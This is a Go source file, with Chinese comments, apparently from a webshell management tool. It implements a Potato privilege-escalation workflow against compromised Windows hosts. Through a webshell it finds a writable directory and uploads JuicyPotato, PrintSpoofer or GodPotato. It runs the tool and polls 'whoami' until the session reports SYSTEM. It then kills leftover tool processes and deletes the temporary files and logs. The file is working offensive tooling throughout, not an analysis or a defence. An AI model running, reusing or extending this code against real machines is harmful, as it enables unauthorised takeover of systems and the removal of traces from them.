package api

import (
	"aspartame/internal/engine"
	"aspartame/internal/engine/fileops"
	"aspartame/internal/engine/potato"
	"aspartame/internal/engine/privesc"
	"aspartame/internal/model"
	"context"
	"crypto/rand"
	"encoding/hex"
	"errors"
	"fmt"
	"io"
	"log/slog"
	"os"
	"path/filepath"
	"strconv"
	"strings"
	"time"
)

func (s *Server) potatoUpload(ctx context.Context, card *model.Card, remote string, data []byte, tid string) fileops.OpResult {
	uctx, t := s.beginTransfer(ctx, fileops.SinkSpec{
		ID:   tid,
		Kind: fileops.KindUpload, Card: card.Name, Path: remote,
		Name: filepath.Base(remote), Total: int64(len(data)),
	})
	defer t.End(errTransferAbort)
	res := s.engine.Files().Upload(uctx, card, remote, data, true, t.Progress)
	fileops.EndWith(t, res)
	return res
}

// potatoPrepareDir 依次尝试候选目录，并用一次小文件写入确认可写
// （Mkdir 对已存在但当前用户只读的目录也会成功，必须实测写权限）。
func (s *Server) potatoPrepareDir(ctx context.Context, card *model.Card, candidates []string) (string, error) {
	var last error
	for _, dir := range candidates {
		if strings.TrimSpace(dir) == "" {
			continue
		}
		if res := s.engine.Files().Mkdir(ctx, card, dir); !res.Success {
			last = errors.New(res.Message)
			continue
		}
		probe := privesc.RemoteJoin(dir, ".potato_probe_"+randomHex(3))
		res := s.engine.Files().Upload(ctx, card, probe, []byte("probe"), true, nil)
		if !res.Success {
			last = errors.New(res.Message)
			continue
		}
		_ = s.engine.Files().Delete(ctx, card, probe, false)
		slog.Info("potato: 远端目录就绪", "card", card.Name, "dir", dir)
		return dir, nil
	}
	if last == nil {
		last = errors.New("没有可用的远端目录")
	}
	return "", errors.New("准备远端目录失败: " + last.Error())
}

func potatoDirCandidates(explicit string, card *model.Card, env potato.Env) []string {
	if strings.TrimSpace(explicit) != "" {
		return []string{fileops.StripShellFilename(explicit)}
	}
	var out []string
	add := func(d string) {
		d = strings.TrimRight(strings.ReplaceAll(strings.TrimSpace(d), `\`, "/"), "/")
		if d == "" {
			return
		}
		for _, x := range out {
			if strings.EqualFold(x, d) {
				return
			}
		}
		out = append(out, d)
	}
	add("C:/Windows/Temp")
	add(env.TempDir)
	add(fileops.StripShellFilename(card.WebshellDir))
	return out
}

func (s *Server) potatoRunTool(ctx context.Context, card *model.Card, cmdLine, logPath string, timeout time.Duration) (string, string) {
	full := cmdLine + " > " + potato.QuoteWin(winPath(logPath)) + " 2>&1"
	slog.Info("potato: 执行工具", "card", card.Name, "cmd", full, "timeout", timeout.String())
	start := time.Now()
	resp := s.engine.Exec(ctx, card, full, engine.ExecOptions{Timeout: timeout})
	status, ok, bodyLen, errMsg := 0, false, 0, ""
	if resp != nil {
		status, ok, bodyLen = resp.Status, resp.OK, len(resp.Body)
		if resp.Err != nil {
			errMsg = resp.Err.Error()
		}
	}
	text := s.potatoReadText(ctx, card, logPath)
	slog.Info("potato: 工具启动返回", "card", card.Name,
		"elapsed", time.Since(start).Round(time.Millisecond).String(),
		"status", status, "ok", ok, "respBytes", bodyLen, "err", errMsg,
		"toolLogBytes", len(text), "toolLogTail", tailText(text, 600))
	if text != "" {
		return text, ""
	}
	if resp != nil && strings.TrimSpace(resp.Body) != "" {
		return strings.TrimSpace(resp.Body), ""
	}
	if resp != nil && resp.Err != nil {
		return "", resp.Err.Error()
	}
	return "", ""
}

func (s *Server) potatoReadText(ctx context.Context, card *model.Card, path string) string {
	text, _, _, err := s.engine.Files().ReadText(ctx, card, path)
	if err != nil {
		return ""
	}
	return strings.TrimSpace(text)
}

func (s *Server) potatoWaitText(ctx context.Context, card *model.Card, path string, max time.Duration) (string, bool) {
	return s.potatoWaitFile(ctx, card, path, max, false)
}

// potatoWaitNonEmpty 等待文件出现且内容非空。用于 whoami / 输出文件：
// 重定向会先创建 0 字节文件、再写入内容，只看“存在”会抢在写入前读到空串。
func (s *Server) potatoWaitNonEmpty(ctx context.Context, card *model.Card, path string, max time.Duration) (string, bool) {
	return s.potatoWaitFile(ctx, card, path, max, true)
}

// potatoWaitWhoamiAfterTool 在工具进程退出后决定还要不要等 whoami。
//
// 不同工具的成功日志不同（JuicyPotato=authresult/CreateProcessWithTokenW，
// PrintSpoofer=CreateProcessAsUser，GodPotato=Run command as user），统一按
// 成功信号给 6 秒；COM 10038、CLSID not found、只有点号、空日志等明确失败
// 只留 1.5 秒给文件落盘，避免每轮固定空等 15/25 秒。
func (s *Server) potatoWaitWhoamiAfterTool(ctx context.Context, card *model.Card, whoFile, toolLog, toolOut string) (string, bool, time.Duration) {
	logText := s.potatoReadText(ctx, card, toolLog)
	if logText == "" {
		logText = toolOut
	}
	wait := 6 * time.Second
	switch {
	case strings.Contains(logText, "authresult"),
		strings.Contains(logText, "CreateProcessWithTokenW"),
		strings.Contains(logText, "CreateProcessAsUser"),
		strings.Contains(logText, "Run command as user"):
		// 成功信号：批处理通常几百毫秒内写出 whoami。
	case logText == "",
		strings.Contains(logText, "COM -> recv failed"),
		strings.Contains(logText, "not found"),
		strings.Contains(logText, "Exiting"),
		strings.Contains(logText, "ERROR"),
		// 只有 Testing + 一行点号说明卡在 COM/NTLM 握手，不会再拉起 cmd。
		strings.Contains(logText, "Testing") && strings.Contains(logText, ".."):
		wait = 1500 * time.Millisecond
	}
	who, ok := s.potatoWaitFileEvery(ctx, card, whoFile, wait, true, 400*time.Millisecond)
	return who, ok, wait
}

func (s *Server) potatoWaitFile(ctx context.Context, card *model.Card, path string, max time.Duration, requireText bool) (string, bool) {
	return s.potatoWaitFileEvery(ctx, card, path, max, requireText, 1500*time.Millisecond)
}

// potatoWaitFileEvery 是 potatoWaitFile 的可调轮询版本。
// 工具已经退出时用 400ms 轮询，几秒内就能确认 whoami 是否真的生成。
func (s *Server) potatoWaitFileEvery(ctx context.Context, card *model.Card, path string, max time.Duration, requireText bool, every time.Duration) (string, bool) {
	if every <= 0 {
		every = 1500 * time.Millisecond
	}
	deadline := time.Now().Add(max)
	start := time.Now()
	attempt := 0
	var lastErr error
	for {
		attempt++
		// 轮询时文件不存在是常态：先 Exists 探测，避免每 1.5s 让 ReadText
		// 在 fileops 层打一条 “读取文件返回错误” 的 WARN。
		exists, err := s.engine.Files().Exists(ctx, card, path)
		empty := false
		if err != nil {
			lastErr = err
		} else if exists {
			text, _, _, rerr := s.engine.Files().ReadText(ctx, card, path)
			if rerr == nil {
				if requireText && strings.TrimSpace(text) == "" {
					// 文件刚被重定向创建，内容还没写入：继续等，别把空串当结果。
					empty = true
				} else {
					// 命令没有输出时文件可能是空的，但存在即代表执行完成。
					slog.Info("potato: 远端文件已生成", "card", card.Name, "path", path,
						"elapsed", time.Since(start).Round(time.Millisecond).String(), "bytes", len(text))
					return text, true
				}
			} else {
				lastErr = rerr
			}
		}
		if attempt == 1 || attempt%4 == 0 || empty {
			slog.Info("potato: 等待远端文件", "card", card.Name, "path", path,
				"try", attempt, "elapsed", time.Since(start).Round(time.Second).String(),
				"exists", exists, "empty", empty)
		}
		if time.Now().After(deadline) {
			if lastErr != nil {
				slog.Warn("potato: 等待远端文件超时", "card", card.Name, "path", path, "wait", max, "err", lastErr)
			} else {
				slog.Warn("potato: 等待远端文件超时", "card", card.Name, "path", path, "wait", max)
			}
			return "", false
		}
		select {
		case <-ctx.Done():
			return "", false
		case <-time.After(every):
		}
	}
}

// potatoWhoAmINow 连续取几次 whoami，返回最后一次成功的结果；
// 与 potatoWaitWhoAmI 不同，它不会在看到 SYSTEM 时提前返回（恢复身份时要用最新值）。
func (s *Server) potatoWhoAmINow(ctx context.Context, card *model.Card, attempts int) (string, bool) {
	var last string
	ok := false
	for i := 0; i < attempts; i++ {
		if i > 0 {
			select {
			case <-ctx.Done():
				return last, ok
			case <-time.After(2 * time.Second):
			}
		}
		resp := s.engine.Exec(ctx, card, "whoami", engine.ExecOptions{Timeout: 20 * time.Second})
		if resp != nil && resp.OK && strings.TrimSpace(resp.Body) != "" {
			last = strings.TrimSpace(resp.Body)
			ok = true
		}
	}
	return last, ok
}

func (s *Server) potatoWaitWhoAmI(ctx context.Context, card *model.Card, attempts int) (string, bool) {
	var last string
	for i := 0; i < attempts; i++ {
		if i > 0 {
			select {
			case <-ctx.Done():
				return last, false
			case <-time.After(2 * time.Second):
			}
		}
		resp := s.engine.Exec(ctx, card, "whoami", engine.ExecOptions{Timeout: 20 * time.Second})
		if resp != nil && resp.OK && strings.TrimSpace(resp.Body) != "" {
			last = strings.TrimSpace(resp.Body)
			if potato.IsSystemUser(last) {
				return last, true
			}
		}
	}
	return last, last != ""
}

func (s *Server) potatoDelete(ctx context.Context, card *model.Card, paths ...string) {
	clean := make([]string, 0, len(paths))
	for _, p := range paths {
		if strings.TrimSpace(p) != "" {
			clean = append(clean, p)
		}
	}
	switch len(clean) {
	case 0:
		return
	case 1:
		_ = s.engine.Files().Delete(ctx, card, clean[0], false)
	default:
		// 一次 del 清掉本轮所有临时文件：每次失败了都逐个 Delete 会在
		// 多轮 CLSID 重试时额外产生几十个请求。
		quoted := make([]string, len(clean))
		for i, p := range clean {
			quoted[i] = potato.QuoteWin(winPath(p))
		}
		_ = s.engine.Exec(ctx, card, "del /f /q "+strings.Join(quoted, " ")+" >nul 2>&1",
			engine.ExecOptions{Timeout: 15 * time.Second})
	}
}

// potatoToolBaseName 返回远端工具文件名，用于 taskkill。
func potatoToolBaseName(remote string) string {
	p := strings.ReplaceAll(strings.TrimSpace(remote), `\`, "/")
	if i := strings.LastIndex(p, "/"); i >= 0 {
		p = p[i+1:]
	}
	return p
}

// potatoKillTool 结束仍在运行的 Potato 工具进程。
//
// JuicyPotato 在 NTLM 中继拿不到令牌时会卡在等待循环里：既不退出，也不会拉起
// 批处理，只会一直占着监听端口。调用方确认提权失败后必须清掉这个残留进程，
// 否则下一轮很容易继续失败。
func (s *Server) potatoKillTool(ctx context.Context, card *model.Card, remote string) {
	name := potatoToolBaseName(remote)
	if name == "" {
		return
	}
	kctx, cancel := context.WithTimeout(ctx, 15*time.Second)
	defer cancel()
	start := time.Now()
	resp := s.engine.Exec(kctx, card, "taskkill /f /im "+potato.QuoteWin(name)+" >nul 2>&1", engine.ExecOptions{Timeout: 15 * time.Second})
	ok, out, errMsg := false, "", ""
	if resp != nil {
		ok, out = resp.OK, strings.TrimSpace(resp.Body)
		if resp.Err != nil {
			errMsg = resp.Err.Error()
		}
	}
	slog.Info("potato: 清理残留工具进程", "card", card.Name, "name", name, "ok", ok,
		"ms", time.Since(start).Milliseconds(), "err", errMsg, "out", clipText(out, 300))
}

// potatoLogFileStates 在失败路径记录关键产物是否存在（whoami/输出/退出码）。
// 合并成一条 if exist 探测，避免每次失败额外发 3~4 个请求。
func (s *Server) potatoLogFileStates(ctx context.Context, card *model.Card, files map[string]string) {
	var probes []string
	for label, path := range files {
		if strings.TrimSpace(path) == "" {
			continue
		}
		q := potato.QuoteWin(winPath(path))
		probes = append(probes, fmt.Sprintf("if exist %s (echo %s=1) else (echo %s=0)", q, label, label))
	}
	if len(probes) == 0 {
		return
	}
	resp := s.engine.Exec(ctx, card, strings.Join(probes, " & "), engine.ExecOptions{Timeout: 15 * time.Second})
	ok, out, errMsg := false, "", ""
	if resp != nil {
		ok, out = resp.OK, strings.TrimSpace(resp.Body)
		if resp.Err != nil {
			errMsg = resp.Err.Error()
		}
	}
	slog.Info("potato: 远端文件状态", "card", card.Name, "ok", ok, "err", errMsg,
		"states", clipText(out, 1200))
}

// potatoDiagnose 收集失败现场：工具残留进程、监听端口、BITS/Spooler 服务、当前身份。
// 只写日志、不改变流程；合并成一条命令，减少失败路径上的请求数。
func (s *Server) potatoDiagnose(ctx context.Context, card *model.Card, remoteTool string, port int) {
	dctx, cancel := context.WithTimeout(ctx, 30*time.Second)
	defer cancel()
	var parts []string
	if name := potatoToolBaseName(remoteTool); name != "" {
		parts = append(parts, fmt.Sprintf(`(tasklist /fi "imagename eq %s")`, name))
	}
	if port > 0 {
		parts = append(parts, fmt.Sprintf("(netstat -ano | findstr :%d || echo NO_MATCH)", port))
	}
	parts = append(parts, "(sc query bits & sc query Spooler)", "whoami")
	cmd := strings.Join(parts, " & echo ---- & ")
	start := time.Now()
	resp := s.engine.Exec(dctx, card, cmd, engine.ExecOptions{Timeout: 20 * time.Second})
	ok, out, errMsg := false, "", ""
	if resp != nil {
		ok, out = resp.OK, strings.TrimSpace(resp.Body)
		if resp.Err != nil {
			errMsg = resp.Err.Error()
		}
	}
	slog.Info("potato: 诊断", "card", card.Name, "cmd", cmd, "ok", ok,
		"ms", time.Since(start).Milliseconds(), "err", errMsg, "out", clipText(out, 2000))
}

// potatoToolFailureLog 重新读取工具日志并清理卡住的工具进程。
// potatoRunTool 只取第一次读到的内容，往往只有 “Testing ...” 和几个点；
// 失败后重新读一次才能拿到工具最后的真实报错。
func (s *Server) potatoToolFailureLog(ctx context.Context, card *model.Card, remoteTool, toolLog string) string {
	text := s.potatoReadText(ctx, card, toolLog)
	s.potatoKillTool(ctx, card, remoteTool)
	return text
}

func readLocalFile(path string) ([]byte, error) {
	f, err := os.Open(path)
	if err != nil {
		return nil, err
	}
	defer f.Close()
	return io.ReadAll(io.LimitReader(f, potatoMaxAssetSize+1))
}

func randomHex(n int) string {
	buf := make([]byte, n)
	if _, err := rand.Read(buf); err != nil {
		return strconv.FormatInt(time.Now().UnixNano(), 16)
	}
	return hex.EncodeToString(buf)
}

// winPath 把 API 内部统一的正斜杠路径转成 Windows 命令行更常用的反斜杠形式。
func winPath(p string) string {
	p = strings.TrimSpace(p)
	if p == "" {
		return p
	}
	return strings.ReplaceAll(p, "/", `\`)
}

func lastNonEmptyLine(s string) string {
	lines := strings.Split(strings.ReplaceAll(s, "\r", ""), "\n")
	for i := len(lines) - 1; i >= 0; i-- {
		if v := strings.TrimSpace(lines[i]); v != "" {
			return v
		}
	}
	return ""
}

func joinOutput(a, b string) string {
	a, b = strings.TrimSpace(a), strings.TrimSpace(b)
	switch {
	case a == "":
		return b
	case b == "":
		return a
	default:
		return a + "\n" + b
	}
}
